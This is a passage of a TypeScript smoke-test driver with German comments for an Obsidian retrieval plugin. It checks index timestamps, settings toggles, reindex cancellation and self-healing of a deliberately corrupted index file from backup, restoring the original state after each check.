            // Neusäen (Task „Stempel gehen verloren …“): alle Stempel echt, dann `resolveAndReconnectEmbedder` (sät einen neuen LiveIndexer) und eine
            // Notiz-Änderung über den Drain. Ohne den Snapshot des Vorgängers schriebe der Persist `[0, 0]` für jede andere Zeile (gemessen: 18 von 20).
            schreibe(echt);
            await main.evaluate(`await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].loadIndex(); return true;`);
            await main.evaluate(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              await p.resolveAndReconnectEmbedder();
              await new Promise((r) => setTimeout(r, 1100));
              await p.pendingQueue.add(${JSON.stringify(dec.paths[1])});
              await p.drainPending();
              return true;`);
            const auf = decodeContainer((() => { const b = readFileSync(indexDatei); return b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer; })());
            const nullen = (auf.stamps ?? []).filter((st) => st[0] === 0 && st[1] === 0).length;
            const gleich = (auf.stamps ?? []).every((st, i) => st[0] === echt[i]![0] && st[1] === echt[i]![1]);
            record(N27.stempelNeusaeen, auf.stamps !== undefined && nullen === 0 && gleich,
              `Stempel auf der Platte nach Neusäen und Drain von ${dec.paths[1]}: ${auf.stamps === undefined ? "kein Stempel-Feld" : `${nullen} von ${auf.paths.length} Zeilen auf [0,0]`}${gleich ? ", alle wie vorher" : ", nicht alle wie vorher"}`);
          }
        }
      } catch (e) {
        for (const n of stempelPunkte) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      } finally {
        // Die Original-Bytes zurück (nur im Staging-Vault) und neu laden, damit die folgenden Abschnitte den Aufbau-Zustand sehen.
        if (originalBytes && indexDatei) {
          try {
            writeFileSync(indexDatei, originalBytes);
            await main.evaluate(`await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].loadIndex(); return true;`);
          } catch (e) { console.log(`  ! Index im Staging-Vault konnte nicht zurückgesetzt werden: ${String(e)}`); }
        }
      }
    }

    // --- 7m. Linkschutz-Einstellung (Welle 27, Kit `link-settings`) -----------------------------------------------------------
    // Die Gruppe steht hinter dem Chat, beide Schalter sind im Default aus; ein Klick schreibt `allowObsidianLinks` und `allowLocalImages` (das
    // Chat-Fenster liest sie je Antwort über einen Getter). Die Wirkung auf einen Link misst die Probe „Links … erscheinen nicht als klickbarer Link“
    // für den Standard; mit dem Schalter an bleibt das Ziel eines `obsidian://`-Links (Kit-Test), hier wird nur die Verdrahtung gemessen.
    if (nur === null) {
      const N27 = W27_PUNKTE;
      try {
        await schliesseEinstellungen(main);
        await openSettings(main);
        const sicht = await attachTo("settings", port, vault);
        if (!sicht) unmeasured(N27.linkEinstellung, "Einstellungs-Fenster nicht erreichbar");
        else {
          try {
            const liesDom = `
              const gruppe = [...document.querySelectorAll(".setting-item")].filter((e) => ["Allow obsidian:// links", "Show local images from the vault"].includes(e.querySelector(".setting-item-name")?.textContent ?? ""));
              return { zeilen: gruppe.length, an: gruppe.map((e) => e.querySelector(".checkbox-container")?.classList.contains("is-enabled") ?? null) };`;
            // Das Einstellungs-Fenster ist ein eigener Renderer ohne `app`: die Werte kommen aus dem Hauptfenster.
            const liesWerte = () => main.evaluate<{ links: boolean; bilder: boolean }>(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              return { links: p.settings.allowObsidianLinks, bilder: p.settings.allowLocalImages };`);
            const klick = `
              const z = [...document.querySelectorAll(".setting-item")].find((e) => e.querySelector(".setting-item-name")?.textContent === "Allow obsidian:// links");
              z?.querySelector(".checkbox-container")?.click(); await new Promise((r) => setTimeout(r, 700)); return true;`;
            const dom = await sicht.evaluate<{ zeilen: number; an: (boolean | null)[] }>(liesDom);
            const vorher = await liesWerte();
            await sicht.evaluate(klick);
            const an = await liesWerte();
            await sicht.evaluate(klick);
            const zurueck = await liesWerte();
            record(N27.linkEinstellung, dom.zeilen === 2 && vorher.links === false && vorher.bilder === false && dom.an.every((x) => x === false) && an.links === true && an.bilder === false && zurueck.links === false,
              `Zeilen ${dom.zeilen} · vorher links ${String(vorher.links)}/Bilder ${String(vorher.bilder)} · nach dem Klick links ${String(an.links)} · zurück ${String(zurueck.links)}`);
            // Die Modellliste kommt nachgeladen: auf die Bedienelemente warten.
            const gruppe = await pollUntil(sicht, `
              const d = document.querySelector(".okit-function-models");
              if (!d) return null;
              const zeilen = [...d.querySelectorAll(".setting-item")];
              if (zeilen.length !== 2 || !zeilen.every((z) => z.querySelector("select, input"))) return null;
              return { offen: d.querySelector(".okit-collapsible-header")?.getAttribute("aria-expanded") === "true", namen: zeilen.map((z) => z.querySelector(".setting-item-name")?.textContent ?? "") };`, 8000, 300) as { offen: boolean; namen: string[] } | null;
            record(N27.modellJeFunktion, !!gruppe && gruppe.offen === false,
              gruppe ? `offen ${String(gruppe.offen)} · Zeilen ${gruppe.namen.join(" | ")}` : "Gruppe oder Bedienelemente fehlen");
            // Bild der aufgeklappten Gruppe: Layout belegt kein DOM-Prüfpunkt.
            const bilder = process.env.BILDER;
            if (bilder && gruppe) {
              await sicht.evaluate(`const d = document.querySelector(".okit-function-models"); d.querySelector(".okit-collapsible-header").click(); d.scrollIntoView({ block: "center" }); await new Promise((r) => setTimeout(r, 600)); return true;`);
              const shot = await sicht.send("Page.captureScreenshot", { format: "png" });
              const daten = (shot.result as { data?: string } | undefined)?.data;
              if (daten) writeFileSync(`${bilder}/modell-je-funktion.png`, Buffer.from(daten, "base64"));
              await sicht.evaluate(`document.querySelector(".okit-function-models .okit-collapsible-header").click(); return true;`);
            }
          } finally { sicht.close(); await schliesseEinstellungen(main); }
        }
      } catch (e) {
        if (!bilanz.eintraege().some((x) => x.name === N27.linkEinstellung)) unmeasured(N27.linkEinstellung, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 7n. Abbruch des Voll-Reindex (Welle 28, code-kit 0.37.6) ----------------------------------------------------------
    // Ein Abbruch wirkt erst an der Gruppengrenze (`EMBED_BATCH` = 32 Chunks); das Fixture hat 29 Chunks (gemessen 2026-10-26), also eine einzige
    // Gruppe. Der Treiber ergänzt darum im Renderer 70 Pfade zur Liste des Laufs (`vaultMarkdownPaths` und `adapter.read` umhüllt, keine Datei im
    // Vault) und bremst `embed` des LiveIndexer um 400 ms, damit der Lauf nicht schon vorbei ist. In der zweiten Gruppe legt er eine echte Notiz an
    // (der echte Weg: `vault.create` → Ereignis → Debounce → `update`), wartet, bis sie im Indexer steht, und löst den Befehl „Cancel reindex“ aus.
    // Punkt 1: die Notiz steht danach im Index UND in `index.bin`. Punkt 2: unter fremdem Modell auf der Platte (hier ein umgeschriebenes Manifest)
    // bleibt `index.bin` Byte für Byte gleich. Beide Läufe schreiben im STAGING-Vault; die Original-Bytes stehen danach wieder da.
    if (nur === null) {
      const N28 = W28_PUNKTE;
      let originalBytes: Buffer | null = null;
      let indexDatei = "";
      const NEU = "W28-Abbruch-Notiz.md";
      try {
        const idle = `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return p.pendingQueue.size === 0 && !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0 ? true : null;`;
        const bereit = await pollUntil<boolean>(main, idle, 150000, 1000);
        const stagingRoot = process.env.STAGING_VAULTS_DIR;
        const indexDir = await main.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.indexDir;`);
        indexDatei = stagingRoot ? join(stagingRoot, vault, indexDir, "index.bin") : "";
        if (!bereit) for (const n of Object.values(N28)) unmeasured(n, "die Warteschlange wurde nicht leer (Start-Drain), kein sauberer Ausgangspunkt");
        else if (!stagingRoot || !existsSync(indexDatei) || indexDatei.includes("_snapshots")) for (const n of Object.values(N28)) unmeasured(n, "kein Index im Staging-Vault zum Präparieren");
        else {
          originalBytes = readFileSync(indexDatei);
          const alsAb = (b: Buffer): ArrayBuffer => b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer;
          const dec = decodeContainer(alsAb(originalBytes));

          /** Ein abgebrochener Voll-Reindex: `mitNotiz` legt in der zweiten Gruppe `NEU` an und wartet, bis der Indexer sie führt. */
          const abbruchLauf = async (mitNotiz: boolean, weg: "plugin" | "indexer"): Promise<{ gruppen: number; imIndexer: boolean; imIndex: boolean; fehler: string | null }> => {
            await main.evaluate(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              const li = p.liveIndexer; const emb = li.embedder;
              const warte = (ms) => new Promise((r) => setTimeout(r, ms));
              const extra = Array.from({ length: 70 }, (_, i) => "W28-Abbruch/n" + String(i).padStart(2, "0") + ".md");
              const adapter = app.vault.adapter;
              // Die Originale werden zurückgesetzt, nicht per delete entfernt: ob sie Eigenschaft der Instanz oder des Prototyps sind, ist hier nicht bekannt.
              const listeOrig = p.vaultMarkdownPaths, leseOrig = adapter.read, embedOrig = emb.embed;
              p.vaultMarkdownPaths = () => [...listeOrig.call(p), ...extra];
              adapter.read = (pfad) => extra.includes(pfad) ? Promise.resolve("# Wegwerf " + pfad + "\\nInhalt einer Wegwerf-Notiz für die Gruppenbildung des Voll-Reindex.") : leseOrig.call(adapter, pfad);
              const orig = (texts) => embedOrig.call(emb, texts);
              const w = window.__w28 = { gruppen: 0, fertig: false, fehler: null, live: false, restore: () => { p.vaultMarkdownPaths = listeOrig; adapter.read = leseOrig; emb.embed = embedOrig; } };
              emb.embed = async function (texts) {
                if (w.live) return orig(texts);
                w.gruppen++;
                await warte(400);
                if (w.gruppen === 2) {
                  w.live = true;
                  try {
                    ${mitNotiz ? `// Wie am Schreibtisch: erst die leere Datei, dann der Text (das Plugin hört auf "modify", nicht auf "create").
                    const datei = await app.vault.create(${JSON.stringify(NEU)}, "");
                    await app.vault.modify(datei, "# Neu\\nwährend des Laufs angelegt");
                    for (let i = 0; i < 150 && !li.noteVectors.has(${JSON.stringify(NEU)}); i++) await warte(100);` : ""}
                    ${weg === "plugin" ? `app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":cancel-reindex")});` : "li.cancelReindex();"}
                  } catch (e) { w.fehler = String(e); }
                  finally { w.live = false; }
                }
                return orig(texts);
              };
              ${weg === "plugin"
                ? "p.reindexVault()"
                : "li.reindexAll(p.vaultMarkdownPaths(), (pfad) => adapter.read(pfad)).then((r) => { if (!r.cancelled) w.fehler = 'der Lauf wurde nicht abgebrochen'; })"
              }.then(() => { w.fertig = true; }, (e) => { w.fertig = true; w.fehler = String(e); });
              return true;`);
            const fertig = await pollUntil<boolean>(main, `return window.__w28 && window.__w28.fertig ? true : null;`, 90000, 500);
            const r = await main.evaluate<{ gruppen: number; imIndexer: boolean; imIndex: boolean; fehler: string | null }>(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              const w = window.__w28;
              const out = { gruppen: w.gruppen, imIndexer: p.liveIndexer.noteVectors.has(${JSON.stringify(NEU)}), imIndex: !!p.index && p.index.rowFor(${JSON.stringify(NEU)}) !== -1, fehler: w.fehler };
              w.restore(); delete window.__w28;
              return out;`);
            return fertig ? r : { ...r, fehler: r.fehler ?? "der Lauf endete nicht binnen 90 s" };
          };

          // Punkt 1: Notiz während des Laufs, Abbruch, danach im Index und auf der Platte
          const l1 = await abbruchLauf(true, "plugin");
          const platte1 = decodeContainer(alsAb(readFileSync(indexDatei)));
          const aufPlatte = platte1.paths.includes(NEU);
          if (l1.fehler !== null) unmeasured(N28.abbruchLive, `der Lauf meldete einen Fehler: ${l1.fehler}`);
          else if (l1.gruppen !== 2) unmeasured(N28.abbruchLive, `der Abbruch fiel nicht in die zweite Gruppe (${l1.gruppen} Gruppen embeddet): die Messung traf das Fenster nicht`);
          else record(N28.abbruchLive, l1.imIndexer && l1.imIndex && aufPlatte,
            `Abbruch nach Gruppe ${l1.gruppen} · Notiz im Indexer: ${l1.imIndexer} · im geladenen Index: ${l1.imIndex} · in index.bin: ${aufPlatte} (${platte1.paths.length} Pfade auf der Platte)`);

          // Aufräumen der Notiz und der Platte, bevor Punkt 2 ein fremdes Manifest schreibt
          await main.evaluate(`
            const f = app.vault.getAbstractFileByPath(${JSON.stringify(NEU)});
            if (f) await app.vault.delete(f);
            return true;`);
          await pollUntil<boolean>(main, idle, 60000, 500);
          writeFileSync(indexDatei, originalBytes);
          await main.evaluate(`await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].loadIndex(); return true;`);

          // Punkt 2: dieselbe Platte, aber mit dem Manifest eines fremden Modells; Abbruch ohne Notiz
          const fremd = Buffer.from(encodeContainer({ ...(dec.manifest as object), embedding_model: "w28-fremdes-modell" } as never, dec.paths, new Uint8Array(dec.matrix), dec.stamps));
          writeFileSync(indexDatei, fremd);
          const l2 = await abbruchLauf(false, "indexer");
          const nach2 = readFileSync(indexDatei);
          const gleich = nach2.equals(fremd);
          // Zur Auskunft, nicht als Bedingung: derselbe Abbruch über den Plugin-Weg. `reindexVault` schreibt nach dem Lauf selbst (`persist("reindex")`, der
          // Voll-Ersatz darf jedes Modell stempeln), die Platte ändert sich dort also auch dann, wenn der Abbruch im Indexer nichts schreibt.
          writeFileSync(indexDatei, fremd);
          const l3 = await abbruchLauf(false, "plugin");
          const nach3 = readFileSync(indexDatei);
          const modell3 = (decodeContainer(alsAb(nach3)).manifest as { embedding_model?: string }).embedding_model ?? "?";
          if (l2.fehler !== null) unmeasured(N28.abbruchModell, `der Lauf meldete einen Fehler: ${l2.fehler}`);
          else if (l2.gruppen !== 2) unmeasured(N28.abbruchModell, `der Abbruch fiel nicht in die zweite Gruppe (${l2.gruppen} Gruppen embeddet): die Messung traf das Fenster nicht`);
          else record(N28.abbruchModell, gleich,
            `Abbruch im Indexer nach Gruppe ${l2.gruppen} · index.bin gleich geblieben: ${gleich} · zur Auskunft, Plugin-Weg (reindexVault, ${l3.gruppen} Gruppen): index.bin gleich geblieben: ${nach3.equals(fremd)}, Modell im Manifest danach ${modell3} (davor w28-fremdes-modell)`);        }
      } catch (e) {
        for (const n of Object.values(N28)) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      } finally {
        // Umhüllungen weg (falls ein Abbruch sie stehen ließ), Notiz weg, Original-Bytes zurück, neu laden: die folgenden Abschnitte sehen den Aufbau-Zustand.
        try {
          await main.evaluate(`
            if (window.__w28) { window.__w28.restore(); delete window.__w28; }
            const f = app.vault.getAbstractFileByPath(${JSON.stringify(NEU)});
            if (f) await app.vault.delete(f);
            return true;`);
          await pollUntil<boolean>(main, `
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            return p.pendingQueue.size === 0 && !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0 ? true : null;`, 60000, 500);
          if (originalBytes && indexDatei) {
            writeFileSync(indexDatei, originalBytes);
            await main.evaluate(`await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].loadIndex(); return true;`);
          }
        } catch (e) { console.log(`  ! Aufräumen nach dem Abbruch-Punkt: ${String(e)}`); }
      }
    }

    // --- 8. Auto-Heal-Kaskade: defekter Container ohne Endpunkt ------------
    // Der einzige Prüfpunkt, der die VERDRAHTUNG misst statt der Entscheidung. `planAutoHeal`
    // ist unit-getestet — der Bug von 2026-08-14 lag aber in `attemptAutoHeal`: die
    // Backup-Übernahme hing hinter einem `if (!ready) return`, wer offline war blieb dauerhaft
    // auf dem defekten Container sitzen. Genau diese Kombination wird hier hergestellt:
    // Container kaputt UND kein erreichbarer Embedding-Endpunkt. Vor dem Fix bliebe der Index
    // dauerhaft weg — das ist die Gegenprobe, die den Punkt aussagekräftig macht.
    //
    // Der Prüfpunkt fasst echte Nutzerdaten an (`index.bin` liegt im gesyncten Vault). Er
    // sichert die Original-Bytes im Renderer, bevor er sie kippt, und das `finally` schreibt
    // sie zurück; die Auto-Heal-Kaskade selbst ist die zweite Absicherung.
    const healPre = await main.evaluate<{ ok: boolean; reason?: string; noteCount?: number; indexPath?: string; backups?: number }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      const before = p.api.status();
      if (!before.indexed || !before.noteCount) return { ok: false, reason: "kein geladener Index" };
      const backups = await p.listBackups();
      if (!backups.length) return { ok: false, reason: "kein geräte-lokales Backup vorhanden" };
      const indexPath = p.settings.indexDir + "/index.bin";
      // Original-Bytes im Renderer parken statt 1,4 MB über die CDP-Grenze zu schieben.
      window.__vaultRagSmokeIndex = await app.vault.adapter.readBinary(indexPath);
      return { ok: true, noteCount: before.noteCount, indexPath, backups: backups.length };
    `);

    if (!healPre.ok) {
      console.log(`  – Auto-Heal-Kaskade: übersprungen — ${healPre.reason ?? "Voraussetzung fehlt"}`);
    } else {
      const indexPath = healPre.indexPath as string;
      // Ab hier ist Aufräumen Pflicht — Marke setzen, BEVOR irgendetwas verändert wird.
      healRestore = { indexPath, savedEndpoints: null };
      const saved = await main.evaluate<unknown>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const saved = JSON.parse(JSON.stringify(p.settings.embeddingEndpoints));
        // Notices MITSCHREIBEN statt am Ende nachsehen: sie blenden nach 10 s aus, die Kaskade
        // darf aber bis zu 90 s brauchen. Ein Blick danach misst nur, wer zufaellig noch steht.
        //
        // ACHTUNG: beobachtet wird activeDocument, NICHT document — an Obsidian 1.13.7 gemessen:
        // eine Notice landet im aktiven Fenster, und sobald ein Treiber app.setting.open()
        // gemacht hat, ist das Obsidians Einstellungs-FENSTER (eigenes Dokument im selben
        // Renderer). n.noticeEl.getRootNode() === document ist dann false und
        // document.querySelectorAll(".notice") bleibt leer — auch nach Page.bringToFront.
        // Wer hier document nimmt, misst "keine Notice", obwohl eine da war.
        // (Kein Backtick in diesem Block: der Renderer-Code steht selbst in einem Template-Literal.)
        // Beide Dokumente zu beobachten ist billiger als zu raten, welches gerade gilt.
        window.__vaultRagSmokeNotices = [];
        const collect = (records) => {
          for (const rec of records) {
            for (const node of rec.addedNodes) {
              if (node.nodeType !== 1) continue;
              const hit = node.classList.contains("notice") ? node : node.querySelector?.(".notice");
              if (hit) window.__vaultRagSmokeNotices.push(hit.textContent.trim());
            }
          }
        };
        window.__vaultRagSmokeObservers = [];
        const docs = new Set([document, typeof activeDocument !== "undefined" ? activeDocument : document]);
        for (const doc of docs) {
          const obs = new MutationObserver(collect);
          obs.observe(doc.body, { childList: true, subtree: true });
          window.__vaultRagSmokeObservers.push(obs);
        }
        // Endpunkt tot stellen — über die Einstellungen, nicht über das Netz: ein Port, auf dem
        // nichts lauscht, ist der einzige Weg, "kein Embedder" reproduzierbar herzustellen.
        p.settings.embeddingEndpoints = [{ url: "http://127.0.0.1:9" }];
        await p.saveSettings();
        // Container kippen: EIN Byte hinter dem Header genügt, die CRC32 des Payloads schlägt an.
        // Truncaten wäre der falsche Reiz — das ergibt "no-index", einen anderen Pfad.
        const bytes = new Uint8Array(window.__vaultRagSmokeIndex.slice(0));
        const at = Math.floor(bytes.length / 2);
        bytes[at] = bytes[at] ^ 0xff;
        await app.vault.adapter.writeBinary(${JSON.stringify("__PATH__")}, bytes.buffer);
        // Das Alter des Backups trägt sein Name (built_at des gesicherten Containers); die Heil-Regel (Welle 23) schreibt ein
        // Backup ohne erreichten Endpunkt nur zurück, wenn es jünger als 7 Tage ist. Damit dieser Punkt nicht mit dem Kalender
        // altert, bekommen alle Backups einen Namen von JETZT (jeweils eine Millisekunde früher als das vorige).
        const root = p.backupsRoot();
        const alt = await p.backupNames();
        const nun = Date.now();
        for (let i = 0; i < alt.length; i++) {
          await app.vault.adapter.rename(root + "/" + alt[i], root + "/" + new Date(nun - 1000 - i).toISOString().replace(/[:.]/g, "-"));
        }
        // Neu laden: der Reload ist der einzige Weg in loadIndex() → corrupt → attemptAutoHeal.
        await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
        await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
        return saved;
      `.replace("__PATH__", indexPath));
      healRestore.savedEndpoints = saved;

      // Warten auf der NODE-Seite: die Kaskade läuft detacht (Backup lesen, CRC prüfen,
      // persistieren) und braucht bei 1,4 MB spürbar länger als ein Renderer-Tick.
      const healed = await pollUntil<{ indexed: boolean; noteCount: number }>(main, `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (!p || !p.api) return null;
        const s = p.api.status();
        return s.indexed ? s : null;
      `, 90_000, 2000);
      const healNotices = await main.evaluate<string[]>(`
        const seen = window.__vaultRagSmokeNotices || [];
        for (const obs of window.__vaultRagSmokeObservers || []) obs.disconnect();
        delete window.__vaultRagSmokeObservers;
        delete window.__vaultRagSmokeNotices;
        return seen;
      `);

      record("Defekter Container heilt sich ohne Endpunkt aus dem Backup",
        healed !== null && healed.noteCount > 0,
        healed
          ? `${healed.noteCount} Notizen wieder da (vorher ${healPre.noteCount ?? 0})`
          : "Index blieb weg — vor dem Fix von 0.24.0 war genau das das Verhalten");
      // Die Notice ist Teil der Zusage: das Backup kann älter sein, und der Nutzer muss das
      // erfahren, statt einen stillschweigend unvollständigen Index zu benutzen.
      //
      // NUR DIE EIGENEN NOTICES ZAEHLEN. `.notice` ist Obsidians GETEILTER Toast — jedes
      // installierte Plugin schreibt hinein. Ein Punkt, der bloss `length > 0` prueft, wird von
      // einer fremden Meldung gruen gemacht, die zufaellig in dieselben bis zu 90 Sekunden
      // faellt; er belegt dann nichts ueber unsere Heilung. (Dach-Messung 2026-08-30: sechs
      // Treiber lesen den geteilten Kanal, drei ungefiltert — dieser war einer davon. In
      // koda-agent war dieselbe Fehlerklasse an `.view-action`/`.modal-container` zweimal die
      // Ursache, einmal fuer einen gruenen Punkt, der seinen Gegenstand nie beruehrt hat.)
      // Erkannt am Plugin-Praefix, das unsere Notices tragen ("Vault Retrieval: " bzw.
      // "vault-rag: ") — beide Schreibweisen kommen in `src/i18n/strings.ts` vor.
      const ownNotice = /vault[-\s]?rag|vault retrieval/i;
      const healOwn = healNotices.filter(n => ownNotice.test(n));
      const healForeign = healNotices.filter(n => !ownNotice.test(n));
      record("Die Heilung meldet sich, statt still einen aelteren Stand zu benutzen",
        healOwn.length > 0,
        healOwn.length
          ? `„${healOwn.join(" | ").slice(0, 160)}“`
          : `keine EIGENE Notice waehrend des Laufs${healForeign.length ? ` (${healForeign.length} fremde gesehen und verworfen)` : ""}`);
      // --- 8b. Heil-Regel: ein altes Backup ohne erreichten Endpunkt wird NICHT in den gesyncten Ordner geschrieben ---------
      // Entscheidung Johannes 2026-10-15 (`decideHealWrite`, code-kit 0.28.0). Der Endpunkt ist weiter tot (die Sitzung ist
      // frisch geladen, es hat noch keiner geantwortet); die Backups tragen jetzt einen Namen von vor acht Tagen. Erwartet:
      // der Index bleibt weg, der Container auf der Platte bleibt der defekte, die eigene Notice nennt den Grund. Gegenstück ist
      // der Punkt davor (frisches Backup, derselbe Aufbau): dort wird geheilt. Ohne die Regel heilte auch dieser Lauf.
      {
        const alt = await main.evaluate<{ names: number; flipped: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          window.__vaultRagSmokeNotices = [];
          const collect = (records) => {
            for (const rec of records) for (const node of rec.addedNodes) {
              if (node.nodeType !== 1) continue;
              const hit = node.classList.contains("notice") ? node : node.querySelector?.(".notice");
              if (hit) window.__vaultRagSmokeNotices.push(hit.textContent.trim());
            }
          };
          window.__vaultRagSmokeObservers = [];
          for (const doc of new Set([document, typeof activeDocument !== "undefined" ? activeDocument : document])) {
            const obs = new MutationObserver(collect); obs.observe(doc.body, { childList: true, subtree: true }); window.__vaultRagSmokeObservers.push(obs);
          }
          const root = p.backupsRoot();
          const names = await p.backupNames();
          const vor = Date.now() - 8 * 24 * 3600 * 1000;
          for (let i = 0; i < names.length; i++) {
            await app.vault.adapter.rename(root + "/" + names[i], root + "/" + new Date(vor - 1000 - i).toISOString().replace(/[:.]/g, "-"));
          }
          const bytes = new Uint8Array(window.__vaultRagSmokeIndex.slice(0));
          const at = Math.floor(bytes.length / 2);
          bytes[at] = bytes[at] ^ 0xff;
          await app.vault.adapter.writeBinary(${JSON.stringify(indexPath)}, bytes.buffer);
          window.__vaultRagSmokeFlippedAt = at;
          await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
          await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
          return { names: names.length, flipped: at };
        `);
        // Eine Frist, in der die Kaskade sonst längst fertig wäre (Punkt davor: Heilung binnen Sekunden), dann messen.
        await new Promise((r) => setTimeout(r, 12_000));
        const nach = await main.evaluate<{ indexed: boolean; onDisk: boolean; notices: string[] }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const seen = window.__vaultRagSmokeNotices || [];
          for (const obs of window.__vaultRagSmokeObservers || []) obs.disconnect();
          delete window.__vaultRagSmokeObservers; delete window.__vaultRagSmokeNotices;
          const disk = new Uint8Array(await app.vault.adapter.readBinary(${JSON.stringify(indexPath)}));
          const orig = new Uint8Array(window.__vaultRagSmokeIndex);
          const stillBroken = disk[window.__vaultRagSmokeFlippedAt] !== orig[window.__vaultRagSmokeFlippedAt];
          delete window.__vaultRagSmokeFlippedAt;
          return { indexed: !!(p && p.api && p.api.status().indexed), onDisk: stillBroken, notices: seen };
        `);
        const eigene = nach.notices.filter((n) => ownNotice.test(n));
        const nennt = eigene.some((n) => /older than 7 days|älter als 7 Tage/i.test(n));
        record(HEAL_ALT_PUNKT, alt.names > 0 && !nach.indexed && nach.onDisk && nennt,
          `${alt.names} Backup(s) auf „vor 8 Tagen“ · Index geladen: ${nach.indexed} · Container auf Platte noch defekt: ${nach.onDisk} · Notice mit Grund: ${nennt}${eigene.length ? "" : " (keine eigene Notice)"}`);
      }
    }

    // --- 8c. Abbruchsicherheit, „keine Notiz offen“, modelInfo-Frist (Welle 48) ---------------------------------------
    try {
      await messeW48(main);
    } catch (e) {
      for (const n of W48_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
    }

    // Laden ohne Fehler (Welle 30): ganz am Ende, weil das Neuladen den nicht gespeicherten Zustand der Stub-Lage verwirft (am Anfang kippten 25 spätere Punkte). Die Konsole wird per Haken auf console.error gelesen.
    try {
      const laden = await main.evaluate<{ fehler: string[]; gegen: number; wirft: string | null; da: boolean }>(`
        const fehler = []; const alt = console.error; const orig = window.onerror;
        console.error = (...a) => { fehler.push(a.map(String).join(" ")); return alt.apply(console, a); };
        const onrej = (e) => fehler.push("unhandled: " + String(e.reason));
        window.addEventListener("unhandledrejection", onrej);
        let wirft = null;
        try {
          for (let i = 0; i < 2; i++) { await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)}); await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)}); }
          await new Promise(r => setTimeout(r, 800));
        } catch (e) { wirft = String(e); }
        const sauber = fehler.slice();
        // Gegenprobe (CORE-TEST-13): zwei überlappende Ladevorgänge MÜSSEN den Fehler erzeugen, sonst sähe der Haken ihn nicht und „keine Fehler“ hieße nichts.
        fehler.length = 0;
        try {
          await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
          await Promise.allSettled([app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)}), app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)})]);
          await new Promise(r => setTimeout(r, 500));
          await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)}); await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
        } catch (e) { wirft = wirft ?? ("Gegenprobe: " + String(e)); }
        const gegen = fehler.filter((f) => f.includes("existing view type")).length;
        console.error = alt; window.removeEventListener("unhandledrejection", onrej);
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        for (let i = 0; i < 80 && !(p && p.api && p.api.status().indexed); i++) await new Promise(r => setTimeout(r, 250));
        return { fehler: sauber, gegen, wirft, da: !!p && !!p.api };`);
      const detail = `geworfen: ${laden.wirft ?? "nichts"} · Konsolenfehler bei sequentiellem Laden: ${laden.fehler.length === 0 ? "keine" : laden.fehler.join(" | ").slice(0, 200)} · Plugin wieder da: ${laden.da} · Gegenprobe (überlappendes Laden): ${laden.gegen}× „existing view type“`;
      if (laden.gegen === 0) unmeasured(LADEN_PUNKT, `die Gegenprobe (zwei überlappende Ladevorgänge) erzeugte den bekannten Fehler nicht: der Haken sähe ihn nicht — ${detail}`);
      else record(LADEN_PUNKT, laden.wirft === null && laden.fehler.length === 0 && laden.da, detail);
    } catch (e) {
      unmeasured(LADEN_PUNKT, `Neuladen nicht messbar: ${String(e)} — nichts gemessen`);
    }
    } // Ende rest

    // --- 8d. Vorlagen-Befehle (Welle 50) -------------------------------------------------------------------------
    if (laeuft("vorlagen")) {
      try {
        await messeVorlagen(main);
      } catch (e) {
        for (const n of VORLAGEN_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 8e. Ausfallmeldung und Markieren (Welle 50) ---------------------------------------------------------------
    if (laeuft("meldung")) {
      try {
        await messeMeldung(main);
      } catch (e) {
        for (const n of MELDUNG_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 8e. Smart Apply und die Eigenschaften einer Notiz (Welle 50) ----------------------------------------------
    if (laeuft("eigenschaften")) {
      try {
        await messeEigenschaften(main);
      } catch (e) {
        for (const n of EIGENSCHAFTEN_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 8g. Index eines anderen Geräts (Welle 50) -------------------------------------------------------------------
    if (laeuft("geraete")) {
      try {
        await heilungZurueck();
